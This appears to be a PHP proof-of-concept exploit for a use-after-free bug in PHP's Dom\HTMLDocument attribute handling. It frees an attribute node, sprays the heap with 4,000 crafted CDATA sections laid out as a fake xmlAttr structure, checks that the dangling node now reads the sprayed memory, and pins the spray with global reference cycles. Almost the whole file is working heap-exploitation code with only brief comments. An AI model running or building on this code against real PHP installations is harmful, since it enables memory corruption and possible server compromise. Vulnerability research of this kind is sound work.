<?php
error_reporting(0);
register_shutdown_function(function(){ exit(0); });

// UAF via Dom\HTMLDocument
$dom1 = Dom\HTMLDocument::createEmpty();
$a1 = $dom1->createAttribute("my-attribute");
$c = $dom1->appendChild($dom1->createElement("container"));
$a2 = $dom1->createAttribute("my-attribute");
$a4 = $dom1->createAttributeNS("urn:a", "my-attribute");
$c->setAttributeNode($a1);
$c->setAttributeNode($a4);
@$c->setAttributeNode($a2);
@$c->setAttributeNode($a1);  // FREE a2's xmlAttr (96 bytes → chunk 112)

// CDATA spray via DOMDocument (xmlNewCDataBlock → xmlStrndup → preserves null bytes)
$dom2 = new DOMDocument();

// Build 95-byte spray with null bytes (type=2 at offset 8)
$base = str_repeat("\xCC", 95);
// _private: non-null
$base[0] = "\x01"; $base[1] = "\x01"; $base[2] = "\x01"; $base[3] = "\x01";
$base[4] = "\x01"; $base[5] = "\x01"; $base[6] = "\x01"; $base[7] = "\x01";
// type = XML_ATTRIBUTE_NODE (2) at offset 8
$base[8] = "\x02"; $base[9] = "\x00"; $base[10] = "\x00"; $base[11] = "\x00";
// padding
$base[12] = "\x00"; $base[13] = "\x00"; $base[14] = "\x00"; $base[15] = "\x00";
// name = 0xBBBBBBBBBBBBBBBB (recognizable pattern)
$base[16] = "\xBB"; $base[17] = "\xBB"; $base[18] = "\xBB"; $base[19] = "\xBB";
$base[20] = "\xBB"; $base[21] = "\xBB"; $base[22] = "\xBB"; $base[23] = "\xBB";
// parent at offset 40: non-null
$base[40] = "\x01"; $base[41] = "\x00"; $base[42] = "\x00"; $base[43] = "\x00";
$base[44] = "\x00"; $base[45] = "\x00"; $base[46] = "\x00"; $base[47] = "\x00";

$spray = [];
for ($i = 0; $i < 4000; $i++) {
    $spray[] = $dom2->createCDATASection($base);
}

// Check: nodeType should be 2 (XML_ATTRIBUTE_NODE)
$type = @$a2->nodeType;
echo "type=$type (expected 2)\n";
echo "hex=0x" . dechex($type) . "\n";

gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];
$GLOBALS['_ca'][] = $spray;
